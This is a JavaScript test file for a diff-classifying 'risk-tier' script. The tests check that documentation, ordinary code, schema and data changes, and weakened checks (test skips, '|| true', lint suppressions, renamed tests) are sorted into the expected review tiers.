import { tempFolder } from './temp.mjs';
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { ghFileReader, parseDiff, riskTier } from '../plugins/bstack/scripts/risk-tier.mjs';

const SCRIPT = fileURLToPath(new URL('../plugins/bstack/scripts/risk-tier.mjs', import.meta.url));

const file = (p, { add = [], del = [], created = false, deleted = false } = {}) =>
  [`diff --git a/${p} b/${p}`, created ? 'new file mode 100644' : '', deleted ? 'deleted file mode 100644' : '', `--- a/${p}`, `+++ b/${p}`,
    ...del.map(l => `-${l}`), ...add.map(l => `+${l}`)].filter(Boolean).join('\n');
const addedAsHead = diff => p => parseDiff(diff).find(f => f.path === p)?.added.join('\n') ?? null;
const WEAKENED = 'weakened';
const grade = r => (r.tier === 1 && r.reasons.some(x => x.startsWith('weakened check: ')) ? WEAKENED : r.tier);
const tier = (...files) => { const diff = files.join('\n'); return grade(riskTier(diff, { readFile: addedAsHead(diff) })); };

test('docs only is tier 0', () => {
  assert.equal(tier(file('README.md', { add: ['words'] }), file('docs/setup.md', { add: ['more'] })), 0);
});

test('agent instructions, requirements and the language allowlist are not docs', () => {
  assert.equal(tier(file('AGENTS.md', { add: ['rule'] })), 1);
  assert.equal(tier(file('requirements.txt', { add: ['httpx'] })), 1);
  assert.equal(tier(file('.github/danish-allowed.txt', { add: ['app/*.py'] })), 1);
});

test('ordinary code and config are tier 1', () => {
  assert.equal(tier(file('app/main.py', { add: ['x = 1'] })), 1);
  assert.equal(tier(file('.github/workflows/ci.yml', { add: ['      - run: pytest -q'] })), 1);
  assert.equal(tier(file('app/routes.py', { add: ['@app.post("/items")'] })), 1);
});

test('data, schema and side effects are tier 2', () => {
  assert.equal(tier(file('app/schema.sql', { add: ['CREATE TABLE t (id int);'] })), 2);
  assert.equal(tier(file('app/db.py', { add: ['conn.execute("DELETE FROM orders WHERE id = ?")'] })), 2);
  assert.equal(tier(file('app/db.py', { add: ['conn.execute("INSERT INTO rows VALUES (?)")'] })), 2);
  assert.equal(tier(file('app/notify.py', { add: ['httpx.post(url, json=payload)'] })), 2);
  assert.equal(tier(file('crates/web/src/publish.rs', { add: ['let r = client.post(url).send().await?;'] })), 2);
  assert.equal(tier(file('app/importer.py', { add: ['rows = parse(f)'] })), 2);
  assert.equal(tier(file('app/auth.py', { add: ['return True'] })), 2);
  assert.equal(tier(file('n8n/build-requests.js', { add: ['const x = 1;'] })), 2);
});

test('comments mentioning risky words stay tier 1', () => {
  assert.equal(tier(file('app/main.py', { add: ['# we never DELETE FROM here'] })), 1);
});

test('weakened checks are tier 1, marked weakened', () => {
  assert.equal(tier(file('tests/test_api.py', { add: ['@pytest.mark.skip("flaky")'] })), WEAKENED);
  assert.equal(tier(file('tests/test_api.py', { deleted: true, del: ['def test_a():', '    assert a()'] })), WEAKENED);
  assert.equal(tier(file('tests/test_api.py', { del: ['def test_b():', '    assert b()'] })), WEAKENED);
  assert.equal(tier(file('tests/test_api.py', { del: ['    assert x == 1'], add: ['    x'] })), WEAKENED);
  assert.equal(tier(file('app/main.py', { add: ['import os  # noqa: F401'] })), WEAKENED);
  assert.equal(tier(file('.github/workflows/ci.yml', { del: ['      - run: pyright'] })), WEAKENED);
  assert.equal(tier(file('.github/workflows/ci.yml', { add: ['        continue-on-error: true'] })), WEAKENED);
});

test('markdown that names a suppression token is not a suppression', () => {
  assert.equal(tier(file('plugins/bstack/agents/comment-critic.md', { add: ['Look for `eslint-disable`, `# noqa` and `@ts-ignore`.'] })), 1);
  assert.equal(tier(file('docs/guide.md', { add: ['Never add `type: ignore`.'] })), 0);
});

test('markdown that names a test skip or an allowed failure is not a weakened check', () => {
  assert.equal(tier(file('plugins/bstack/agents/reviewer.md', { add: ['Flag a new `it.skip(` or `|| true`.'] })), 1);
  assert.equal(tier(file('docs/ci.md', { add: ['Never add `continue-on-error: true` or `@pytest.mark.skip`.'] })), 0);
});

test('a test skip or an allowed failure outside prose is a weakened check', () => {
  assert.equal(tier(file('tests/api.test.mjs', { add: ["it.skip('flaky', () => {});"] })), WEAKENED);
  assert.equal(tier(file('.github/workflows/ci.yml', { add: ['      - run: npm test || true'] })), WEAKENED);
  assert.equal(tier(file('.github/workflows/ci.yml', { add: ['        continue-on-error: true'] })), WEAKENED);
  assert.equal(tier(file('package.json', { add: ['    "test": "node --test || true",'] })), WEAKENED);
  assert.equal(tier(file('scripts/check.sh', { add: ['pyright || true'] })), WEAKENED);
});

test('an allowed failure in a CMakeLists.txt is a weakened check', () => {
  const line = 'add_custom_target(check COMMAND sh -c "ctest || true")';
  assert.equal(tier(file('CMakeLists.txt', { add: [line] })), WEAKENED);
  assert.equal(tier(file('src/CMakeLists.txt', { add: [line] })), WEAKENED);
});

test('an allowed failure in a command file that Claude Code executes is a weakened check', () => {
  assert.equal(tier(file('.claude/commands/test.md', { add: ['!`npm test || true`'] })), WEAKENED);
  assert.equal(tier(file('plugins/x/commands/check.md', { add: ['!`node --test || true`'] })), WEAKENED);
  assert.equal(tier(file('plugins/x/commands/check.md', { add: ['Run `npm test || true` and report.'] })), WEAKENED);
});

test('an allowed failure in an executed line of a markdown file is a weakened check', () => {
  assert.equal(tier(file('plugins/bstack/skills/x/SKILL.md', { add: ['!`npm test || true`'] })), WEAKENED);
  assert.equal(tier(file('docs/x.md', { add: ['Run it: !`node --test || true`'] })), WEAKENED);
  assert.equal(tier(file('plugins/bstack/agents/x.md', { add: ['!`echo ok` then flag a new `|| true`.'] })), WEAKENED);
});

test('an allowed failure in a fenced block that Claude Code executes is a weakened check', () => {
  assert.equal(tier(file('plugins/bstack/skills/x/SKILL.md', { add: ['```!', 'npm test || true', '```'] })), WEAKENED);
  assert.equal(tier(file('docs/x.md', { add: ['```!', 'node --test || true', '```'] })), WEAKENED);
  assert.equal(tier(file('docs/x.md', { add: ['```! npm test || true```'] })), WEAKENED);
});

test('a fenced block that is not executed, or executes nothing weakened, keeps its tier', () => {
  assert.equal(tier(file('plugins/bstack/skills/x/SKILL.md', { add: ['```!', 'npm test', '```'] })), 1);
  assert.equal(tier(file('docs/x.md', { add: ['```bash', 'npm test || true', '```'] })), 0);
});

test('an edit inside an executed block whose fence is outside the diff is a weakened check', () => {
  const head = ['# Check', '', '```!', 'npm ci', 'npm test || true', '```', '', 'Never write `|| true` yourself.'].join('\n');
  const diff = ['diff --git a/plugins/bstack/skills/x/SKILL.md b/plugins/bstack/skills/x/SKILL.md', '--- a/plugins/bstack/skills/x/SKILL.md',
    '+++ b/plugins/bstack/skills/x/SKILL.md', '@@ -5 +5 @@', '-npm test', '+npm test || true'].join('\n');
  assert.equal(grade(riskTier(diff, { readFile: () => head })), WEAKENED);
  assert.equal(grade(riskTier(diff, { readFile: () => head.replace(/\n/g, '\r\n') })), WEAKENED);
  const prose = diff.replace('+npm test || true', '+Never write `|| true` yourself.');
  assert.equal(grade(riskTier(prose, { readFile: () => head })), 1);
});

test('an allowed failure in a frontmatter hook of a skill or agent file is a weakened check', () => {
  const hook = '          command: "npm test || true"';
  const named = 'Never write `|| true` yourself.';
  const head = ['---', 'name: x', 'description: y', 'hooks:', '  PostToolUse:', '    - matcher: "Edit|Write"', '      hooks:', '        - type: command',
    hook, '---', '', '# X', '', named].join('\n');
  const edit = (p, line) => [`diff --git a/${p} b/${p}`, `--- a/${p}`, `+++ b/${p}`, `+${line}`].join('\n');
  for (const p of ['plugins/bstack/skills/x/SKILL.md', '.claude/agents/a.md', 'plugins/bstack/agents/a.md']) {
    assert.equal(grade(riskTier(edit(p, hook), { readFile: () => head })), WEAKENED, p);
    assert.equal(grade(riskTier(edit(p, hook), { readFile: () => `﻿${head.replace(/\n/g, '\r\n')}` })), WEAKENED, p);
    assert.equal(grade(riskTier(edit(p, named), { readFile: () => head })), 1, p);
  }
});

test('an executed block after frontmatter that names an executed form is a weakened check', () => {
  const p = 'plugins/bstack/skills/x/SKILL.md';
  const named = 'Never write `|| true` yourself.';
  const edit = line => [`diff --git a/${p} b/${p}`, `--- a/${p}`, `+++ b/${p}`, `+${line}`].join('\n');
  const fence = ['---', 'name: x', 'description: Explains the ```! block form', '---', '', '```!', 'npm test || true', '```', '', named].join('\n');
  const inline = ['---', 'name: x', 'description: Lines that start with !` run', '---', '', 'Run !`npm test || true` first.', '', named].join('\n');
  assert.equal(grade(riskTier(edit('npm test || true'), { readFile: () => fence })), WEAKENED);
  assert.equal(grade(riskTier(edit('Run !`npm test || true` first.'), { readFile: () => inline })), WEAKENED);
  assert.equal(grade(riskTier(edit(named), { readFile: () => fence })), 1);
  assert.equal(grade(riskTier(edit(named), { readFile: () => inline })), 1);
});

test('frontmatter whose opening or closing dashes have trailing whitespace is executed', () => {
  const p = 'plugins/bstack/skills/x/SKILL.md';
  const hook = '          command: npm test || true';
  const named = 'Never write `|| true` yourself.';
  const edit = line => [`diff --git a/${p} b/${p}`, `--- a/${p}`, `+++ b/${p}`, `+${line}`].join('\n');
  const head = (open, close) => [open, 'name: x', 'hooks:', '  Stop:', '    - hooks:', '        - type: command', hook, close, '', named].join('\n');
  for (const [open, close] of [['--- ', '---'], ['---', '--- ']]) {
    assert.equal(grade(riskTier(edit(hook), { readFile: () => head(open, close) })), WEAKENED, JSON.stringify([open, close]));
    assert.equal(grade(riskTier(edit(named), { readFile: () => head(open, close) })), 1, JSON.stringify([open, close]));
  }
  const rule = ['# X', '', 'Intro.', '', '---', '', named].join('\n');
  assert.equal(grade(riskTier(edit(named), { readFile: () => rule })), 1);
});

test('an inline command after a code span that ends in ! is executed', () => {
  const p = 'plugins/bstack/skills/x/SKILL.md';
  const edit = line => [`diff --git a/${p} b/${p}`, `--- a/${p}`, `+++ b/${p}`, `+${line}`].join('\n');
  const sameLine = 'Type `cd !` then !`npm test || true`.';
  const nextLine = 'then run !`npm test || true` now.';
  const twoLines = ['---', 'name: x', 'description: y', '---', 'Type `cd !` first,', nextLine].join('\n');
  assert.equal(grade(riskTier(edit(sameLine), { readFile: () => sameLine })), WEAKENED);
  assert.equal(grade(riskTier(edit(nextLine), { readFile: () => twoLines })), WEAKENED);
  const named = 'Type `cd !` then never write `|| true` yourself.';
  assert.equal(grade(riskTier(edit(named), { readFile: () => named })), WEAKENED);
});

test('an inline command right after an argument placeholder is executed', () => {
  const p = 'plugins/bstack/skills/x/SKILL.md';
  for (const line of ['$ARGUMENTS!`npm test || true`', '$name!`npm test || true`']) {
    const head = ['---', 'name: x', 'description: y', '---', 'Run the suite:', line, ''].join('\n');
    const edit = [`diff --git a/${p} b/${p}`, `--- a/${p}`, `+++ b/${p}`, `+${line}`].join('\n');
    assert.equal(grade(riskTier(edit, { readFile: () => head })), WEAKENED, line);
  }
});

test('an empty argument placeholder between ! and the backtick still makes an inline command', () => {
  const p = 'plugins/bstack/skills/x/SKILL.md';
  const edit = line => [`diff --git a/${p} b/${p}`, `--- a/${p}`, `+++ b/${p}`, `+${line}`].join('\n');
  for (const line of ['Run !$ARGUMENTS`npm test || true` first.', 'Run !$target`npm test || true`', 'Run !$1`npm test || true`', 'Run !${x}$ARGUMENTS[0]`npm test || true`', 'Run !$issue-number`npm test || true`', 'Run !$file.path`npm test || true`', 'Run !$navn_ø`npm test || true`']) {
    assert.equal(grade(riskTier(edit(line), { readFile: () => `Intro\n${line}\n` })), WEAKENED, line);
  }
  const head = ['Run !$ARGUMENTS`', 'npm test || true`', '', 'Cost: $5 and `|| true` in prose.'].join('\n');
  assert.equal(grade(riskTier(edit('npm test || true`'), { readFile: () => head })), WEAKENED);
  assert.equal(grade(riskTier(edit('Cost: $5 and `|| true` in prose.'), { readFile: () => head })), 1);
});

test('text that becomes executed once empty argument placeholders are removed is executed', () => {
  const p = 'plugins/bstack/skills/x/SKILL.md';
  const edit = line => [`diff --git a/${p} b/${p}`, `--- a/${p}`, `+++ b/${p}`, `+${line}`].join('\n');
  const fenceOpened = ['```$ARGUMENTS!', 'npm test || true', '```', ''].join('\n');
  assert.equal(grade(riskTier(edit('npm test || true'), { readFile: () => fenceOpened })), WEAKENED);
  const pairingShifted = ['```!', 'echo start', '``$ARGUMENTS`', 'prose', '```!', 'npm test || true', '```', ''].join('\n');
  assert.equal(grade(riskTier(edit('npm test || true'), { readFile: () => pairingShifted })), WEAKENED);
  const spacedName = 'Run !$the mode`npm test || true` now.';
  assert.equal(grade(riskTier(edit(spacedName), { readFile: () => `---\narguments: ["the mode"]\n---\n${spacedName}\n` })), WEAKENED);
});

test('a long run of placeholders after ! is classified quickly', () => {
  const p = 'docs/guide.md';
  const line = `Example: !${'${}'.repeat(40)}x`;
  const edit = [`diff --git a/${p} b/${p}`, `--- a/${p}`, `+++ b/${p}`, '+Never add `|| true`.'].join('\n');
  const started = Date.now();
  riskTier(edit, { readFile: () => `${line}\nNever add \`|| true\`.\n` });
  assert.ok(Date.now() - started < 500, `took ${Date.now() - started} ms`);
});

test('an inline command that continues on the next line is executed there too', () => {
  const p = 'plugins/bstack/skills/x/SKILL.md';
  const edit = line => [`diff --git a/${p} b/${p}`, `--- a/${p}`, `+++ b/${p}`, `+${line}`].join('\n');
  const head = ['Run !`npm test', '|| true` now.', '', 'Never write `|| true` yourself.'].join('\n');
  assert.equal(grade(riskTier(edit('|| true` now.'), { readFile: () => head })), WEAKENED);
  assert.equal(grade(riskTier(edit('Never write `|| true` yourself.'), { readFile: () => head })), 1);
});

test('a prose file whose head cannot be read keeps the weakening rules', () => {
  const diff = file('docs/ci.md', { add: ['Never add `|| true`.'] });
  assert.equal(grade(riskTier(diff)), WEAKENED);
  assert.equal(grade(riskTier(diff, { readFile: () => null })), WEAKENED);
  assert.equal(grade(riskTier(diff, { readFile: () => { throw new Error('404'); } })), WEAKENED);
  assert.equal(grade(riskTier(diff, { readFile: () => 'another text' })), WEAKENED);
});

test('the head of a prose file is read only when an added line matches a weakening rule', () => {
  const read = [];
  const readFile = p => { read.push(p); return 'Never add `|| true`.'; };
  riskTier([file('docs/a.md', { add: ['words'] }), file('app/main.py', { add: ['x = 1 || true'] }), file('docs/ci.md', { add: ['Never add `|| true`.'] })].join('\n'), { readFile });
  assert.deepEqual(read, ['docs/ci.md']);
});

test('a commands directory at the root of a single-plugin repo is executed, not docs', () => {
  assert.equal(tier(file('commands/check.md', { add: ['!`npm test || true`'] })), WEAKENED);
  assert.equal(tier(file('commands/check.md', { add: ['Run the tests.'] })), 1);
});

test('a command file is not docs', () => {
  assert.equal(tier(file('.claude/commands/x.md', { add: ['Run the tests.'] })), 1);
  assert.equal(tier(file('plugins/x/commands/x.md', { add: ['Run the tests.'] })), 1);
});

test('prose in non-source files that names a suppression token is not a suppression', () => {
  assert.equal(tier(file('docs/guide.rst', { add: ['Never add ``type: ignore``.'] })), 0);
  assert.equal(tier(file('plugins/bstack/skills/x/notes.txt', { add: ['Never add `# noqa`.'] })), 1);
  assert.equal(tier(file('docs/guide.adoc', { add: ['Never add `# noqa`.'] })), 0);
});

test('a suppression in a source file outside the CODE extensions is a weakened check', () => {
  assert.equal(tier(file('src/util.mts', { add: ['// @ts-ignore'] })), WEAKENED);
  assert.equal(tier(file('src/util.cts', { add: ['// @ts-ignore'] })), WEAKENED);
  assert.equal(tier(file('src/page.mdx', { add: ['{/* eslint-disable */}'] })), WEAKENED);
  assert.equal(tier(file('notebooks/a.ipynb', { add: ['    "import os  # noqa\\n",'] })), WEAKENED);
  assert.equal(tier(file('src/app.pyw', { add: ['x = f()  # type: ignore'] })), WEAKENED);
  assert.equal(tier(file('bin/tool', { add: ['x = f()  # type: ignore'] })), WEAKENED);
});

test('a suppression in a source file is a weakened check', () => {
  assert.equal(tier(file('src/app.js', { add: ['// eslint-disable-next-line no-console'] })), WEAKENED);
  assert.equal(tier(file('src/app.py', { add: ['x = f()  # noqa: E501'] })), WEAKENED);
  assert.equal(tier(file('src/app.ts', { add: ['// @ts-expect-error legacy'] })), WEAKENED);
  assert.equal(tier(file('src/lib.rs', { add: ['#[allow(dead_code)]'] })), WEAKENED);
});

test('suppression tokens in fixture files are not suppressions', () => {
  assert.equal(tier(file('tests/fixtures/comments/sample.js', { created: true, add: ['// eslint-disable-next-line no-console'] })), 1);
  assert.equal(tier(file('fixtures/a.py', { add: ['import os  # noqa: F401'] })), 1);
  assert.equal(tier(file('src/__fixtures__/a.ts', { add: ['// @ts-ignore'] })), 1);
  assert.equal(tier(file('pkg/testdata/a.rs', { add: ['#[allow(dead_code)]'] })), 1);
});

test('suppression tokens in test files are not suppressions', () => {
  assert.equal(tier(file('tests/x.test.mjs', { add: ["  assert.equal(tier(file('src/app.js', { add: ['// eslint-disable-next-line'] })), 2);"] })), 1);
  assert.equal(tier(file('tests/fixtures/comments/sample.ts', { add: ['// @ts-ignore'] })), 1);
  assert.equal(tier(file('test/test_scan.py', { add: ['    assert count("x = 1  # noqa") == 1'] })), 1);
  assert.equal(tier(file('src/__tests__/a.js', { add: ['// eslint-disable-line'] })), 1);
  assert.equal(tier(file('src/a.test.ts', { add: ['// @ts-expect-error'] })), 1);
  assert.equal(tier(file('pkg/scan_test.rs', { add: ['#[allow(dead_code)]'] })), 1);
});

test('a suppression token in a string in non-test source is a weakened check, the accepted cost of not parsing literals', () => {
  assert.equal(tier(file('src/a.js', { add: ['const s = "eslint-disable";'] })), WEAKENED);
  assert.equal(tier(file('src/scan.mjs', { add: ['const RE = /eslint-disable|@ts-ignore/;'] })), WEAKENED);
  assert.equal(tier(file('src/a.py', { add: ['x = "# noqa"'] })), WEAKENED);
});

test('a data-only .sql test fixture is tier 1, created or modified', () => {
  assert.equal(tier(file('tests/fixtures/comments/sample.sql', { created: true, add: ['-- count rows', 'SELECT id, name', 'FROM t;'] })), 1);
  assert.equal(tier(file('tests/fixtures/db/seed.sql', { created: true, add: ["INSERT INTO t (id, name) VALUES (1, 'a');", 'DELETE FROM t WHERE id = 2;'] })), 1);
  assert.equal(tier(file('tests/fixtures/db/q.sql', { add: ['SELECT a,', '  b', 'FROM t;'], del: ['SELECT a FROM t;'] })), 1);
  assert.equal(tier(file('pkg/test/testdata/seed.sql', { created: true, add: ['SELECT 1;'] })), 1);
});

test('a schema statement in a .sql test fixture is tier 2', () => {
  for (const s of ['CREATE TABLE t (id int);', 'DROP TABLE t;', 'ALTER TABLE t ADD COLUMN x int;']) {
    assert.equal(tier(file('tests/fixtures/db/seed.sql', { created: true, add: [s] })), 2, s);
    assert.equal(tier(file('tests/fixtures/db/seed.sql', { add: ['SELECT 1;', s] })), 2, s);
    assert.equal(tier(file('tests/fixtures/db/seed.sql', { del: [s] })), 2, s);
  }
  assert.deepEqual(riskTier(file('tests/fixtures/db/seed.sql', { add: ['DROP TABLE t;'] })).reasons,
    ['SQL schema statement: tests/fixtures/db/seed.sql']);
});

test('a .sql test fixture whose diff shows no lines keeps the path rule', () => {
  const binary = ['diff --git a/tests/fixtures/db/seed.sql b/tests/fixtures/db/seed.sql', 'new file mode 100644',
    'index 0000000..1234567', 'Binary files /dev/null and b/tests/fixtures/db/seed.sql differ'].join('\n');
  assert.equal(tier(binary), 2);
  assert.equal(tier(file('tests/fixtures/db/seed.sql', { created: true })), 2);
});

test('a .sql file outside a test fixture keeps the path rule', () => {
  assert.equal(tier(file('db/migrations/001_init.sql', { add: ['SELECT 1;'] })), 2);
  assert.equal(tier(file('app/queries.sql', { add: ['SELECT 1;'] })), 2);
  assert.equal(tier(file('fixtures/seed.sql', { created: true, add: ['SELECT 1;'] })), 2);
  assert.equal(tier(file('tests/seed.sql', { created: true, add: ['SELECT 1;'] })), 2);
});

const renamed = (from, to, lines, { headers = false } = {}) =>
  [`diff --git a/${from} b/${to}`, ...(headers ? ['similarity index 95%', `rename from ${from}`, `rename to ${to}`] : []),
    `--- a/${from}`, `+++ b/${to}`, '@@ -18,3 +18,4 @@', ...lines].join('\n');

test('a schema file renamed into a test fixture dir keeps tier 2', () => {
  for (const headers of [false, true]) {
    const migration = riskTier(renamed('migrations/0005_users.sql', 'tests/fixtures/0005_users.sql',
      [' CREATE TABLE t18 (id int);', '+-- fixture copy'], { headers }));
    assert.equal(migration.tier, 2, `migration, headers=${headers}`);
    assert.ok(migration.reasons.includes('schema or migration file: migrations/0005_users.sql'), migration.reasons.join());
    assert.equal(tier(renamed('db/schema.sql', 'tests/fixtures/schema.sql', ["+INSERT INTO t VALUES (1);"], { headers })), 2, `schema, headers=${headers}`);
  }
});

test('a rename within test fixtures keeps the fixture exemptions', () => {
  for (const headers of [false, true]) {
    assert.equal(tier(renamed('tests/fixtures/a/seed.sql', 'tests/fixtures/b/seed.sql', ["+INSERT INTO t VALUES (1);"], { headers })), 1);
    assert.equal(tier(renamed('tests/fixtures/a.js', 'tests/fixtures/b.js', ['+// eslint-disable-next-line'], { headers })), 1);
  }
});

test('a source file renamed into a test dir loses no suppression check', () => {
  assert.equal(tier(renamed('src/a.js', 'tests/fixtures/a.js', ['+// eslint-disable-next-line'], { headers: true })), WEAKENED);
});

test('a runnable test renamed out of the suite is a weakened check', () => {
  for (const headers of [false, true]) {
    for (const [from, to] of [['tests/x.test.mjs', 'tests/x.test.md'], ['tests/test_api.py', 'scripts/api_check.py'], ['src/a.test.ts', 'src/a.test.ts.bak']]) {
      for (const lines of [[], [' x', '+y']]) {
        const r = riskTier(renamed(from, to, lines, { headers }));
        assert.equal(grade(r), WEAKENED, `${from} -> ${to}, headers=${headers}, edited=${lines.length > 0}`);
        assert.ok(r.reasons.includes(`weakened check: test file renamed out of the suite: ${from} -> ${to}`), r.reasons.join());
      }
    }
  }
});

test('a test renamed between runnable test paths is not tier 2 by itself', () => {
  for (const headers of [false, true]) {
    assert.equal(tier(renamed('tests/a.test.mjs', 'tests/b.test.mjs', [], { headers })), 1);
    assert.equal(tier(renamed('tests/a.test.mjs', 'tests/b.test.mjs', [' x', "+const y = 'z';"], { headers })), 1);
  }
});

test('#75: a Java, Kotlin, C#, Ruby or PHP test renamed out of the suite is a weakened check', () => {
  const FROM_TO = [
    ...['java', 'kt', 'cs', 'rb', 'php'].map(ext => [`tests/FooTest.${ext}`, `tests/FooTest.${ext}.md`]),
    ['src/test/java/a/FooTest.java', 'src/main/java/a/FooTest.java'],
    ['spec/foo_spec.rb', 'spec/foo_spec.rb.bak'],
    ['tests/FooTest.php', 'tests/FooTest.html'],
    ['tests/x.test.mjs', 'tests/x.java'],
  ];
  for (const headers of [false, true]) {
    for (const [from, to] of FROM_TO) {
      for (const lines of [[], [' x', '+y']]) {
        assert.deepEqual(riskTier(renamed(from, to, lines, { headers })), { tier: 1, reasons: [`weakened check: test file renamed out of the suite: ${from} -> ${to}`] });
      }
    }
  }
});

test('#75: a Java, Kotlin, C#, Ruby or PHP test renamed within the suite adds no reason', () => {
  for (const [from, to] of [['tests/FooTest.java', 'tests/BarTest.java'], ['tests/FooTest.java', 'tests/FooTest.kt'], ['spec/foo_spec.rb', 'spec/models/foo_spec.rb'], ['src/Foo.java', 'src/Foo.java.md']]) {
    assert.deepEqual(riskTier(renamed(from, to, [], { headers: true })), { tier: 1, reasons: [] }, `${from} -> ${to}`);
  }
});

test('#75: the code rules still do not scan Java, Kotlin, C#, Ruby or PHP', () => {
  for (const ext of ['java', 'kt', 'cs', 'rb', 'php']) {
    const p = `src/users.${ext}`;
    assert.deepEqual(riskTier(quoted(`a/${p}`, `b/${p}`, ['+db.execute("DELETE FROM users")'])), { tier: 1, reasons: [] }, p);
  }
  assert.ok(riskTier(quoted('a/src/users.py', 'b/src/users.py', ['+db.execute("DELETE FROM users")'])).reasons.includes('SQL that deletes data: src/users.py'));
});

const quoted = (a, b, lines) => [`diff --git ${a} ${b}`, `--- ${a}`, `+++ ${b}`, '@@ -1 +1,2 @@', ...lines].join('\n');

test('a quoted path with a space is parsed with its real path', () => {
  const [f] = parseDiff(quoted('"a/docs/my guide.md"', '"b/docs/my guide.md"', ['+words']));
  assert.equal(f?.path, 'docs/my guide.md');
  assert.equal(f.oldPath, null);
  assert.equal(parseDiff('diff --git a/docs/my guide.md b/docs/my guide.md\n+words')[0]?.path, 'docs/my guide.md');
});

test('an octal-escaped non-ASCII path is decoded', () => {
  const [f] = parseDiff(quoted('"a/docs/s\\303\\246t \\"x\\".md"', '"b/docs/s\\303\\246t \\"x\\".md"', ['+words']));
  assert.equal(f?.path, 'docs/sæt "x".md');
  const [r] = parseDiff(quoted('a/old.py', '"b/n\\303\\246w.py"', ['+x = 1']));
  assert.deepEqual([r?.path, r?.oldPath], ['næw.py', 'old.py']);
});

const spaced = {
  modified: ['diff --git a/a b/auth.py b/a b/auth.py', 'index bafc5d9..7a56633 100644', '--- a/a b/auth.py\t', '+++ b/a b/auth.py\t', '@@ -1 +1 @@', '-x=1', '+x=2'],
  deleted: ['diff --git a/a b/gone.py b/a b/gone.py', 'deleted file mode 100644', 'index 4bcfe98..0000000', '--- a/a b/gone.py\t', '+++ /dev/null', '@@ -1 +0,0 @@', '-d'],
  created: ['diff --git a/a b/new.py b/a b/new.py', 'new file mode 100644', 'index 0000000..8ba3a16', '--- /dev/null', '+++ b/a b/new.py\t', '@@ -0,0 +1 @@', '+n'],
  renamed: ['diff --git a/a b/tests/x.test.mjs b/a b/scripts/x.mjs', 'similarity index 100%', 'rename from a b/tests/x.test.mjs', 'rename to a b/scripts/x.mjs'],
};

test('a rename under a directory ending in a space takes its paths from rename from and rename to', () => {
  const r = riskTier(spaced.renamed.join('\n'));
  assert.equal(grade(r), WEAKENED);
  assert.ok(r.reasons.includes('weakened check: test file renamed out of the suite: a b/tests/x.test.mjs -> a b/scripts/x.mjs'), r.reasons.join('; '));
});

test('a modification under a directory ending in a space keeps its real path and no old path', () => {
  const [f] = parseDiff(spaced.modified.join('\n'));
  assert.deepEqual([f?.path, f?.oldPath], ['a b/auth.py', null]);
  const r = riskTier(spaced.modified.join('\n'));
  assert.equal(r.tier, 2);
  assert.ok(r.reasons.includes('auth or secrets code: a b/auth.py'), r.reasons.join('; '));
});

test('a new and a deleted file under a directory ending in a space each parse to one real path', () => {
  const files = parseDiff([...spaced.created, ...spaced.deleted].join('\n'));
  assert.deepEqual(files.map(f => [f.path, f.oldPath, f.created, f.deleted]), [['a b/new.py', null, true, false], ['a b/gone.py', null, false, true]]);
});

test('risky code under a quoted path raises the tier', () => {
  assert.equal(tier(quoted('"a/app/my db.py"', '"b/app/my db.py"', ['+conn.execute("DELETE FROM orders WHERE id = ?")'])), 2);
});

const hunk = (p, lines) => [`diff --git a/${p} b/${p}`, 'index 1111111..2222222 100644', `--- a/${p}`, `+++ b/${p}`, '@@ -1,2 +1,2 @@', ...lines];

test('a removed line starting with -- and an added line starting with ++ stay in the hunk', () => {
  const [sql, c] = parseDiff([...hunk('db/m.sql', ['--- comment', ' keep']), ...hunk('src/m.c', ['+++i;', ' keep'])].join('\n'));
  assert.deepEqual([sql?.path, sql?.removed], ['db/m.sql', ['-- comment']]);
  assert.deepEqual([c?.path, c?.added], ['src/m.c', ['++i;']]);
});

test('the headers of a second file after a hunk still parse as headers', () => {
  const files = parseDiff([...hunk('a.py', ['-x=1', '+x=2']), ...hunk('b.py', ['-y=1', '+y=2'])].join('\n'));
  assert.deepEqual(files.map(f => [f.path, f.added, f.removed]), [['a.py', ['x=2'], ['x=1']], ['b.py', ['y=2'], ['y=1']]]);
});

test('adding tests stays tier 1', () => {
  assert.equal(tier(file('tests/test_api.py', { created: true, add: ['def test_c():', '    assert c()'] })), 1);
});

test('risk-paths.txt raises listed paths', () => {
  const diff = file('app/billing/calc.py', { add: ['x = 2'] });
  assert.equal(riskTier(diff).tier, 1);
  assert.equal(riskTier(diff, { extraPaths: ['app/billing/**'] }).tier, 2);
});

test('a change to the repo risk policy file is tier 2, a nested file of that name is not', () => {
  const r = riskTier(file('.github/risk-paths.txt', { del: ['plugins/**'] }));
  assert.equal(r.tier, 2);
  assert.ok(r.reasons.includes('risk policy file: .github/risk-paths.txt'), r.reasons.join('; '));
  assert.equal(tier(file('docs/.github/risk-paths.txt', { add: ['x'] })), 1);
});

test('risk-tier.mjs without --pr takes risk-paths.txt from the base ref, not the working tree, from any directory', () => {
  const repo = tempFolder('bstack-tier-cli-');
  const git = (...a) => execFileSync('git', ['-C', repo, '-c', 'user.name=t', '-c', 'user.email=t@t', ...a], { encoding: 'utf8' });
  const listed = 'listed in .github/risk-paths.txt: app/main.py';
  const tier2FromRootAndSubdir = () => {
    for (const cwd of [repo, path.join(repo, 'app')]) {
      const r = JSON.parse(execFileSync(process.execPath, [SCRIPT, '--base', 'main'], { cwd, encoding: 'utf8' }));
      assert.equal(r.tier, 2, `${cwd}: ${r.reasons.join('; ')}`);
      assert.ok(r.reasons.includes(listed), `${cwd}: ${r.reasons.join('; ')}`);
    }
  };
  try {
    git('init', '-q', '-b', 'main');
    fs.mkdirSync(path.join(repo, '.github'));
    fs.mkdirSync(path.join(repo, 'app'));
    fs.writeFileSync(path.join(repo, '.github', 'risk-paths.txt'), 'app/*.py\n');
    fs.writeFileSync(path.join(repo, 'app', 'main.py'), 'x = 0\n');
    git('add', '.');
    git('commit', '-q', '-m', 'base');
    git('checkout', '-q', '-b', 'feat');
    fs.writeFileSync(path.join(repo, 'app', 'main.py'), 'x = 1\n');
    fs.writeFileSync(path.join(repo, '.github', 'risk-paths.txt'), '# edited locally\n');
    tier2FromRootAndSubdir();
    fs.rmSync(path.join(repo, '.github', 'risk-paths.txt'));
    git('commit', '-q', '-am', 'drop the policy');
    tier2FromRootAndSubdir();
  } finally {
    fs.rmSync(repo, { recursive: true, force: true });
  }
});

test('reasons name the file', () => {
  const r = riskTier(file('app/schema.sql', { add: ['ALTER TABLE t ADD COLUMN c int;'] }));
  assert.ok(r.reasons.some(x => x.includes('app/schema.sql')));
});

